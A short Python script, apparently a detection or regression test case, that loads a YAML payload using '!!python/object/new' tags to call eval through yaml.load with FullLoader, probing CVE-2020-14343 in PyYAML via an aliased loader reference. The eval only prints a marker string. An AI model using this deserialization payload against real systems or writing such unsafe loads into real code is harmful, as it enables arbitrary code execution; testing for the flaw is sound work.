import yaml

payload = """
!!python/object/new:tuple
- !!python/object/new:map
  - !!python/name:eval
  - ["print('CVE_2020_14343_PROBE_EXECUTED')"]
"""

yaml_module = yaml
first_loader = yaml_module.load
selected_loader = first_loader

print("CASE: alias_module_attribute_vulnerable")
print("PyYAML:", yaml.__version__)
result = selected_loader(payload, Loader=yaml.FullLoader)
print("RUNTIME_REACHED: module attribute alias -> yaml.load")
